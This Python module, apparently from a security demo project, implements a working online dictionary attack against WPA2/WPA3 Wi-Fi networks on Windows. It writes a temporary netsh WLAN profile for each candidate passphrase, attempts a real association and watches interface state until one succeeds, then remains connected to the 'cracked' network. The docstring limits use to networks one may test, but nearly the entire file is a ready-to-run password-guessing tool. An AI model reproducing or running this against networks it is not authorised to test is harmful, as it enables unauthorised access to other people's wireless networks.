"""
REAL WPA2-PSK dictionary attack over actual Wi-Fi associations (Windows/netsh).

Unlike `wifi_audit` (offline MIC maths on a simulated handshake), this module
tests every candidate by genuinely trying to JOIN the chosen network: it writes
a temporary WLAN profile containing the candidate passphrase, asks Windows to
connect with it, and watches `netsh wlan show interfaces` to see whether the
association actually succeeded. A reported password is one this laptop really
authenticated with - no simulation.

Trade-offs vs the offline attack:
  * slow   - each guess is a real association attempt (seconds, not microseconds)
  * loud   - the laptop's Wi-Fi drops and roams while attacking
  * honest - it only reports passwords that REALLY work

Only works on Windows with a wireless interface, on networks you are allowed
to test (your own hotspot in this project).
"""
from __future__ import annotations

import os
import secrets
import shutil
import subprocess
import sys
import tempfile
import time
from xml.sax.saxutils import escape

from .wifi_audit import AuditResult


def _sh(*args, timeout=15) -> str:
    try:
        return subprocess.run(list(args), capture_output=True, text=True,
                              errors="replace", timeout=timeout).stdout or ""
    except (OSError, subprocess.SubprocessError):
        return ""


def interfaces_state() -> dict:
    """Parse `netsh wlan show interfaces` -> {iface, state, ssid, profile, auth}."""
    st = {"iface": "", "state": "", "ssid": "", "profile": "", "auth": ""}
    for line in _sh("netsh", "wlan", "show", "interfaces").splitlines():
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        k, v = k.strip().lower(), v.strip()
        if k == "name" and not st["iface"]:
            st["iface"] = v
        elif k == "state" and not st["state"]:
            st["state"] = v
        elif k == "ssid" and not st["ssid"]:
            st["ssid"] = v
        elif k == "profile" and not st["profile"]:
            st["profile"] = v
        elif k == "authentication" and not st["auth"]:
            st["auth"] = v
    return st


def _auth_value(auth: str) -> str:
    a = (auth or "").lower()
    if "wpa3" in a:
        return "WPA3SAE"
    if "wpa-personal" in a and "wpa2" not in a:
        return "WPAPSK"
    return "WPA2PSK"


def _profile_xml(pname: str, ssid: str, password: str, auth: str) -> str:
    return f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
  <name>{escape(pname)}</name>
  <SSIDConfig><SSID><name>{escape(ssid)}</name></SSID></SSIDConfig>
  <connectionType>ESS</connectionType>
  <connectionMode>manual</connectionMode>
  <MSM>
    <security>
      <authEncryption>
        <authentication>{_auth_value(auth)}</authentication>
        <encryption>AES</encryption>
        <useOneX>false</useOneX>
      </authEncryption>
      <sharedKey>
        <keyType>passPhrase</keyType>
        <protected>false</protected>
        <keyMaterial>{escape(password)}</keyMaterial>
      </sharedKey>
    </security>
  </MSM>
</WLANProfile>
"""


def _connect(iface: str, profile: str):
    args = ["netsh", "wlan", "connect"]
    if iface:
        args += [f"interface={iface}"]
    args += [f"name={profile}"]
    _sh(*args)


def _add_profile(iface: str, path: str, pname: str):
    # NOTE: `add profile` takes no name= arg - the profile name lives in the XML
    args = ["netsh", "wlan", "add", "profile", f"filename={path}"]
    if iface:
        args += [f"interface={iface}"]
    args += ["user=current"]
    _sh(*args)


def _delete_profile(pname: str):
    _sh("netsh", "wlan", "delete", "profile", f"name={pname}")


def online_attack(ssid: str, words: list[str], auth: str = "WPA2-Personal",
                  on_progress=None, on_phase=None,
                  timeout: float = 10.0, poll: float = 1.0) -> AuditResult:
    """Try every candidate passphrase as a REAL association to `ssid`.

    on_progress(tried, total, word) / on_phase(text) stream to the UI.
    Returns AuditResult - `found` is a password that genuinely connected.
    """
    if sys.platform != "win32":
        raise RuntimeError("the real Wi-Fi attack needs Windows (netsh)")
    if not _sh("netsh", "wlan", "show", "interfaces"):
        raise RuntimeError("no wireless interface / netsh unavailable")

    start = time.perf_counter()
    prev = interfaces_state()
    prev_profile = prev.get("profile") or ""
    prev_ssid = prev.get("ssid") or ""
    prev_connected = prev.get("state") == "connected"
    if on_phase:
        on_phase(f"interface '{prev.get('iface') or 'Wi-Fi'}' — currently on "
                 f"'{prev_ssid or 'nothing'}'; previous profile '{prev_profile or '-'}'")

    if prev_connected and prev_ssid == ssid:
        if on_phase:
            on_phase("already on the target network — disconnecting before attacking")
        _sh("netsh", "wlan", "disconnect")
        time.sleep(1.5)

    tmp = tempfile.mkdtemp(prefix="aegisvox-wifi-")
    found = None
    tried = 0
    try:
        for w in words:
            tried += 1
            if on_progress:
                on_progress(tried, len(words), w)
            if on_phase:
                on_phase(f"[{tried}/{len(words)}] real association attempt: '{w}'")
            pname = f"AegisVox-{secrets.token_hex(3)}"
            path = os.path.join(tmp, "profile.xml")
            with open(path, "w", encoding="utf-8") as f:
                f.write(_profile_xml(pname, ssid, w, auth))
            _add_profile(prev.get("iface", ""), path, pname)
            _connect(prev.get("iface", ""), pname)

            t0 = time.time()
            deadline = t0 + timeout
            other_streak = 0
            ok = False
            while time.time() < deadline:
                time.sleep(poll)
                st = interfaces_state()
                on_target = st["state"] == "connected" and st["ssid"] == ssid
                # success only counts if OUR profile is the one connected -
                # otherwise Windows may have auto-joined a saved profile
                ours = (not st["profile"]) or st["profile"] == pname
                if on_target and ours:
                    ok = True
                    break
                if st["state"] == "connected" and st["ssid"] and st["ssid"] != ssid:
                    other_streak += 1
                    if other_streak >= 2 and time.time() - t0 > 4:
                        break                     # gave up, fell back to another net
                else:
                    other_streak = 0
            _delete_profile(pname)
            try:
                os.remove(path)
            except OSError:
                pass
            if ok:
                found = w
                if on_phase:
                    on_phase(f"✔ '{ssid}' ACCEPTED '{w}' — real association succeeded")
                break
            time.sleep(0.4)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
        if found:
            if on_phase:
                on_phase("staying on the cracked network — the attacker is in")
        else:
            _sh("netsh", "wlan", "disconnect")
            if prev_connected and prev_profile:
                if on_phase:
                    on_phase(f"wordlist exhausted — restoring '{prev_ssid}'")
                _connect(prev.get("iface", ""), prev_profile)
                time.sleep(2)

    return AuditResult(ssid, found, tried, time.perf_counter() - start, len(words))
